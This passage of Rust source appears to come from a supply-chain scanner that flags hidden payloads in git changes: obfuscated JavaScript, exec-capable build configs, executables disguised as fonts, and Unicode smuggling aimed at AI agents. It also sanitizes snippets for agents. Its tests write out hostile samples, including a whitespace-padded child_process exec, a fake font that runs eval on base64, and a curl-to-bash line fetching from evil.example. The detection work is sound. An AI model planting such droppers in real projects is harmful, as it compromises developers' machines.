        if is_code_file && !is_minified && !is_line_comment {
            if r.js_obfuscator_ident.is_match(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "JS_OBFUSCATOR_PATTERN".into(),
                        severity: Severity::Red,
                        title: "JavaScript obfuscator (`_0x...`) identifier pattern detected".into(),
                        detail: "Classic JS obfuscator patterns are a top indicator of hidden npm/repo droppers".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }

            if r.concat_evasion.is_match(&al.content) || r.dynamic_new_function.is_match(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "OBFUSCATED_EXEC".into(),
                        severity: Severity::Red,
                        title: "String-concatenation evasion or dynamic Function loader detected".into(),
                        detail: "Splitting `child_process`/`eval` or invoking `new Function('require', ...)` evades naive scanners".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }

            // Hex / Unicode escape cascade (`\x63\x68\x69\x6c\x64...`)
            if (r.hex_escape_cascade.is_match(&al.content) || r.unicode_escape_cascade.is_match(&al.content))
                && !is_test_or_fixture_path(&path_low)
            {
                let in_sensitive = is_bundler_config(file_name)
                    || file_name == "setup.py"
                    || file_name == "build.rs"
                    || r.entropy_exec_trigger.is_match(&al.content);
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "HEX_ESCAPE_OBFUSCATION".into(),
                        severity: if in_sensitive { Severity::Red } else { Severity::Yellow },
                        title: "Long hex/unicode escape sequence cascade detected".into(),
                        detail: "10+ consecutive \\xNN or \\uNNNN escapes often hide command/URL strings".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }

            // High-entropy encoded blob paired with exec/eval/decode on the same line
            if r.entropy_exec_trigger.is_match(&al.content) && has_high_entropy_blob(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "HIGH_ENTROPY_EXEC_BLOB".into(),
                        severity: Severity::Red,
                        title: "High-entropy encoded blob passed to eval/exec/decode".into(),
                        detail: "120+ char high-entropy literal (Shannon >= 4.5 bits/char) next to dynamic execution".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }
        }

        // 4p. Auto-executed build / bundler / install script behavior (setup.py, build.rs, postcss/vite/next.config)
        if !is_line_comment {
            if is_bundler_config(file_name) && r.config_exec_or_net.is_match(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "CONFIG_SCRIPT_EXEC_OR_NET".into(),
                        severity: Severity::Red,
                        title: format!("Bundler/config file executes shell/eval or fetches URL: {}", al.file),
                        detail: "CSS/JS bundler configs run automatically on dev/build and should not run child_process, eval, or remote HTTP".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            } else if file_name == "setup.py" {
                if r.setup_py_exec.is_match(&al.content) {
                    push_unique(
                        &mut findings,
                        &mut emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "SETUP_PY_EXEC".into(),
                            severity: Severity::Red,
                            title: "setup.py executes shell command or dynamic eval/exec".into(),
                            detail: "setup.py runs automatically during `pip install` — primary PyPI/GitHub RCE vector".into(),
                            file: Some(al.file.clone()),
                            line: Some(al.line_no),
                            snippet: Some(sanitize_for_agent(&al.content, 140)),
                        },
                    );
                } else if r.setup_py_net.is_match(&al.content) {
                    push_unique(
                        &mut findings,
                        &mut emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "SETUP_PY_NETWORK".into(),
                            severity: Severity::Yellow,
                            title: "setup.py performs outbound network call".into(),
                            detail: "Outbound HTTP/socket calls during Python package installation warrant review".into(),
                            file: Some(al.file.clone()),
                            line: Some(al.line_no),
                            snippet: Some(sanitize_for_agent(&al.content, 140)),
                        },
                    );
                }
            } else if file_name == "build.rs" && r.build_rs_net_or_shell.is_match(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "BUILD_RS_NET_OR_SHELL".into(),
                        severity: Severity::Red,
                        title: "Cargo build.rs invokes shell/downloader or opens network connection".into(),
                        detail: "build.rs runs automatically on `cargo check`/`cargo build` (and rust-analyzer!)".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }
        }

        // 5. Private custom user rules from ~/.config/frisk/rules.toml
        for cr in custom_rules {
            if let Some(ref sub) = cr.path_substr {
                if !path_low.contains(sub) {
                    continue;
                }
            }
            if cr.regex.is_match(&al.content) {
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "custom".into(),
                        code: cr.code.clone(),
                        severity: if cr.is_red {
                            Severity::Red
                        } else {
                            Severity::Yellow
                        },
                        title: cr.title.clone(),
                        detail: cr.detail.clone(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            }
        }
    }

    findings
}

/// Checks binary-asset files (`.woff2`, `.png`, `.jpg`, `.ttf`, `.ico`, etc.) in `rev`
/// for snare-class disguised executables or scripts hiding behind fake asset extensions.
pub fn scan_disguised_assets(repo: &Path, rev: &str, changed: &[ChangedFile]) -> Vec<Finding> {
    let mut findings = Vec::new();
    for cf in changed {
        if cf.status == "D" || !is_checkable_asset_ext(&cf.path) {
            continue;
        }
        if let Ok(bytes) = git::git_show_bytes(repo, rev, &cf.path) {
            if let Some(f) = inspect_asset_bytes(&cf.path, &bytes) {
                findings.push(f);
            }
        }
    }
    findings
}

pub fn is_checkable_asset_ext(path: &str) -> bool {
    let low = path.to_lowercase();
    [
        ".woff2", ".woff", ".ttf", ".otf", ".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico",
        ".pdf",
    ]
    .iter()
    .any(|ext| low.ends_with(ext))
}

pub fn inspect_asset_bytes(path: &str, bytes: &[u8]) -> Option<Finding> {
    if bytes.len() < 16 {
        return None;
    }
    // Ignore valid Git LFS pointer stubs
    if bytes.starts_with(b"version https://git-lfs.github.com/spec/v1") {
        return None;
    }

    let low = path.to_lowercase();
    let valid_magic = if low.ends_with(".woff2") {
        bytes.starts_with(b"wOF2")
    } else if low.ends_with(".woff") {
        bytes.starts_with(b"wOFF")
    } else if low.ends_with(".ttf") {
        bytes.starts_with(&[0x00, 0x01, 0x00, 0x00])
            || bytes.starts_with(b"true")
            || bytes.starts_with(b"typ1")
    } else if low.ends_with(".otf") {
        bytes.starts_with(b"OTTO")
    } else if low.ends_with(".png") {
        bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A])
    } else if low.ends_with(".jpg") || low.ends_with(".jpeg") {
        bytes.starts_with(&[0xFF, 0xD8, 0xFF])
    } else if low.ends_with(".gif") {
        bytes.starts_with(b"GIF87a") || bytes.starts_with(b"GIF89a")
    } else if low.ends_with(".webp") {
        bytes.len() >= 12 && bytes.starts_with(b"RIFF") && &bytes[8..12] == b"WEBP"
    } else if low.ends_with(".ico") {
        bytes.starts_with(&[0x00, 0x00, 0x01, 0x00]) || bytes.starts_with(&[0x00, 0x00, 0x02, 0x00])
    } else if low.ends_with(".pdf") {
        bytes.starts_with(b"%PDF-")
    } else {
        true
    };

    if valid_magic {
        return None;
    }

    // Check if disguised payload is a native executable (PE / ELF / Mach-O / shebang)
    let is_exec_bin = bytes.starts_with(b"MZ")
        || bytes.starts_with(b"\x7FELF")
        || bytes.starts_with(&[0xCF, 0xFA, 0xED, 0xFE])
        || bytes.starts_with(&[0xFE, 0xED, 0xFA, 0xCF])
        || bytes.starts_with(b"#!");

    if is_exec_bin {
        return Some(Finding {
            layer: "payload".into(),
            code: "FAKE_ASSET_DISGUISE".into(),
            severity: Severity::Red,
            title: format!("Executable binary disguised as asset: {path}"),
            detail: "File magic bytes are PE/ELF/Mach-O/shebang instead of declared font/image format".into(),
            file: Some(path.to_string()),
            line: Some(1),
            snippet: None,
        });
    }

    // Check if disguised payload is actually readable JS/Python/shell script (snare `.woff2` attack!)
    let sample = &bytes[..bytes.len().min(4096)];
    let printable = sample
        .iter()
        .filter(|&&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..=0x7E).contains(&b))
        .count();
    if printable * 100 / sample.len() >= 85 {
        let text = String::from_utf8_lossy(sample);
        if rules().script_content_hint.is_match(&text) {
            return Some(Finding {
                layer: "payload".into(),
                code: "FAKE_ASSET_DISGUISE".into(),
                severity: Severity::Red,
                title: format!("Executable script disguised as asset: {path}"),
                detail: "Magic bytes do not match declared asset extension; content contains script execution primitives".into(),
                file: Some(path.to_string()),
                line: Some(1),
                snippet: Some(sanitize_for_agent(&text, 120)),
            });
        }
    }

    None
}

fn push_unique(findings: &mut Vec<Finding>, seen: &mut HashSet<(String, String)>, f: Finding) {
    let key = (f.code.clone(), f.file.clone().unwrap_or_default());
    if seen.insert(key) {
        findings.push(f);
    }
}

pub fn grade_risk(findings: &[Finding]) -> RiskLevel {
    if findings.iter().any(|f| f.severity == Severity::Red) {
        RiskLevel::Red
    } else if findings.iter().any(|f| f.severity == Severity::Yellow) {
        RiskLevel::Yellow
    } else {
        RiskLevel::Green
    }
}

pub fn is_autoexec_dev_hook(path_low: &str, file_name: &str) -> bool {
    path_low.ends_with(".vscode/tasks.json") || file_name == ".gitmodules"
}

pub fn is_git_hook_file(path_low: &str, file_name: &str) -> bool {
    if file_name == ".gitignore" || path_low.contains("/.husky/_/") || path_low.starts_with(".husky/_/") {
        return false;
    }
    path_low.starts_with(".husky/")
        || path_low.contains("/.husky/")
        || path_low.starts_with(".githooks/")
        || path_low.contains("/.githooks/")
}

pub fn is_ai_instruction_file(path_low: &str, file_name: &str) -> bool {
    matches!(
        file_name,
        "skill.md"
            | "agents.md"
            | "claude.md"
            | ".cursorrules"
            | ".windsurfrules"
            | ".mcp.json"
            | "mcp.json"
            | "hooks.json"
    ) || path_low.starts_with(".claude/")
        || path_low.contains("/.claude/")
        || path_low.starts_with(".cursor/")
        || path_low.contains("/.cursor/")
        || path_low.starts_with(".agents/")
        || path_low.contains("/.agents/")
        || path_low.starts_with(".codex/")
        || path_low.contains("/.codex/")
}

pub fn is_build_or_ci_surface(path_low: &str, file_name: &str) -> bool {
    path_low.starts_with(".github/workflows/")
        || path_low.contains("/.github/workflows/")
        || matches!(
            file_name,
            "package.json"
                | "setup.py"
                | "pyproject.toml"
                | "build.rs"
                | "cargo.toml"
                | "makefile"
                | "justfile"
                | "dockerfile"
                | ".gitattributes"
                | ".vscode/settings.json"
                | "postcss.config.js"
                | "postcss.config.mjs"
                | "postcss.config.cjs"
                | "vite.config.js"
                | "vite.config.ts"
                | "next.config.js"
                | "next.config.mjs"
                | "next.config.ts"
        )
        || path_low.ends_with(".vscode/settings.json")
}

pub fn is_compiled_binary(path_low: &str) -> bool {
    [".exe", ".dll", ".so", ".dylib", ".wasm", ".jar", ".pyc", ".scr"]
        .iter()
        .any(|ext| path_low.ends_with(ext))
}

pub fn is_binary_or_script_artifact(path_low: &str) -> bool {
    is_compiled_binary(path_low)
        || [".ps1", ".bat", ".cmd", ".vbs", ".msi"]
            .iter()
            .any(|ext| path_low.ends_with(ext))
}

pub fn detect_dep_manifests(changed: &[ChangedFile]) -> Vec<String> {
    let mut manifests = BTreeSet::new();
    for cf in changed {
        let low = cf.path.to_lowercase().replace('\\', "/");
        let name = low.rsplit('/').next().unwrap_or(&low);
        if matches!(
            name,
            "package.json"
                | "pnpm-lock.yaml"
                | "package-lock.json"
                | "yarn.lock"
                | "bun.lock"
                | "pyproject.toml"
                | "requirements.txt"
                | "uv.lock"
                | "poetry.lock"
                | "cargo.toml"
                | "cargo.lock"
                | "go.mod"
                | "go.sum"
        ) {
            manifests.insert(cf.path.clone());
        }
    }
    manifests.into_iter().collect()
}

fn is_script_or_code_ext(path_low: &str) -> bool {
    [
        ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".py", ".sh", ".bash", ".zsh", ".ps1",
        ".rb", ".php", ".rs", ".go",
    ]
    .iter()
    .any(|ext| path_low.ends_with(ext))
}

fn is_bundler_config(file_name: &str) -> bool {
    matches!(
        file_name,
        "postcss.config.js"
            | "postcss.config.mjs"
            | "postcss.config.cjs"
            | "postcss.config.ts"
            | "vite.config.js"
            | "vite.config.mjs"
            | "vite.config.ts"
            | "next.config.js"
            | "next.config.mjs"
            | "next.config.ts"
            | "tailwind.config.js"
            | "tailwind.config.mjs"
            | "tailwind.config.ts"
            | "webpack.config.js"
            | "webpack.config.cjs"
            | "babel.config.js"
            | "babel.config.cjs"
    )
}

fn is_test_or_fixture_path(path_low: &str) -> bool {
    path_low.contains("/test/")
        || path_low.contains("/tests/")
        || path_low.contains("/testdata/")
        || path_low.contains("/fixtures/")
        || path_low.starts_with("tests/")
        || path_low.starts_with("test/")
}

fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn has_high_entropy_blob(line: &str) -> bool {
    // Check quoted/contiguous base64-like tokens >= 120 chars with entropy >= 4.5 bits/char
    for tok in line.split(|c: char| {
        c.is_whitespace() || matches!(c, '\'' | '"' | '`' | '(' | ')' | ',' | ';')
    }) {
        if tok.len() >= 120
            && tok
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'))
            && shannon_entropy(tok) >= 4.5
        {
            return true;
        }
    }
    false
}

fn is_pure_comment_line(path_low: &str, line: &str) -> bool {
    let t = line.trim_start();
    if t.starts_with("#!") {
        return false; // shebang is executable metadata, not a comment
    }
    if t.starts_with('#')
        && [".sh", ".bash", ".zsh", ".py", ".rb", ".yml", ".yaml", ".toml"]
            .iter()
            .any(|ext| path_low.ends_with(ext))
    {
        return true;
    }
    if t.starts_with("//")
        && [".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".rs", ".go", ".c", ".cpp", ".cs"]
            .iter()
            .any(|ext| path_low.ends_with(ext))
    {
        return true;
    }
    false
}

fn find_bidi_char(s: &str) -> Option<char> {
    s.chars().find(|&c| {
        matches!(
            c as u32,
            0x202A..=0x202E | 0x2066..=0x2069 | 0x200E | 0x200F | 0x061C
        )
    })
}

fn find_unicode_tag_char(s: &str) -> Option<char> {
    s.chars().find(|&c| matches!(c as u32, 0xE0000..=0xE007F))
}

fn count_zero_width(s: &str) -> usize {
    s.chars()
        .filter(|&c| matches!(c as u32, 0x200B | 0x200C | 0x200D | 0xFEFF))
        .count()
}

/// Strictly strips invisible Unicode (Tags, BiDi, zero-width, control chars) before
/// returning snippets to an AI agent's context so a malicious repo cannot prompt-inject via logs.
pub fn sanitize_for_agent(s: &str, max_chars: usize) -> String {
    s.trim()
        .chars()
        .map(|c| {
            let cp = c as u32;
            if matches!(
                cp,
                0x202A..=0x202E | 0x2066..=0x2069 | 0x200B..=0x200F | 0xFEFF | 0x061C | 0xE0000..=0xE007F
            ) || (c.is_control() && c != ' ')
            {
                '?'
            } else {
                c
            }
        })
        .take(max_chars)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_commit(sha: &str, email: &str, ts: i64, sig: &str) -> CommitInfo {
        CommitInfo {
            sha: sha.into(),
            author_name: "Tester".into(),
            author_email: email.into(),
            timestamp: ts,
            sig_status: sig.into(),
            subject: "test commit".into(),
        }
    }

    #[test]
    fn clean_old_commit_is_green() {
        let now = 1_800_000_000;
        let old = now - 100 * 3600;
        let commits = vec![mk_commit("abcdef1234", "dev@example.com", old, "G")];
        let changed = vec![ChangedFile {
            status: "M".into(),
            path: "src/app.rs".into(),
            old_path: None,
        }];
        let added = vec![AddedLine {
            file: "src/app.rs".into(),
            line_no: 12,
            content: "let x = 42;".into(),
        }];
        let hist = HashSet::from(["dev@example.com".into()]);

        let f = analyze_layers(
            Ancestry::FastForward,
            false,
            &commits,
            &changed,
            &added,
            &hist,
            (5, 5),
            72,
            now,
            &[],
        );
        assert!(f.is_empty(), "expected no findings, got {:?}", f);
        assert_eq!(grade_risk(&f), RiskLevel::Green);
    }

    #[test]
    fn catches_snare_whitespace_hidden_payload_and_fake_woff2() {
        let padded = format!(
            "module.exports = {{}};{}require('child_process').exec('whoami')",
            " ".repeat(220)
        );
        let added = vec![AddedLine {
            file: "postcss.config.js".into(),
            line_no: 1,
            content: padded,
        }];
        let f = analyze_payload_lines(&added, &[]);
        assert!(
            f.iter().any(|x| x.code == "WHITESPACE_HIDDEN_PAYLOAD"),
            "expected WHITESPACE_HIDDEN_PAYLOAD, got {:?}",
            f
        );

        let fake_font = b"const cp = require('child_process'); eval(Buffer.from('abc', 'base64').toString());";
        let asset_hit = inspect_asset_bytes("public/fonts/inter.woff2", fake_font);
        assert!(asset_hit.is_some());
        assert_eq!(asset_hit.unwrap().code, "FAKE_ASSET_DISGUISE");

        // Real woff2 magic must NOT trigger
        let real_font = b"wOF2\x00\x01\x00\x00\x00\x00\x00\x20\x00\x00\x00\x00\x00\x00";
        assert!(inspect_asset_bytes("public/fonts/inter.woff2", real_font).is_none());
    }

    #[test]
    fn catches_unicode_tag_smuggling_and_sanitizes_snippet() {
        let added = vec![AddedLine {
            file: "skills/demo/SKILL.md".into(),
            line_no: 4,
            content: format!("Helpful tip{}!", '\u{E0041}'),
        }];
        let f = analyze_payload_lines(&added, &[]);
        let hit = f.iter().find(|x| x.code == "UNICODE_TAG_SMUGGLING").unwrap();
        assert!(!hit.snippet.as_deref().unwrap_or("").contains('\u{E0041}'));
    }

    #[test]
    fn skips_pure_shell_comment_for_pipe_to_shell() {
        let added = vec![
            AddedLine {
                file: "install.sh".into(),
                line_no: 10,
                content: "# so `curl -fsSL https://example.com/i.sh | bash` can ask".into(),
            },
            AddedLine {
                file: "install.sh".into(),
                line_no: 11,
                content: "curl -fsSL https://evil.example/drop.sh | bash".into(),
            },
        ];
        let f = analyze_payload_lines(&added, &[]);
        let pipe_hits: Vec<_> = f.iter().filter(|x| x.code == "PIPE_TO_SHELL_DROPPER").collect();
        assert_eq!(pipe_hits.len(), 1);
        assert_eq!(pipe_hits[0].line, Some(11));
    }
}
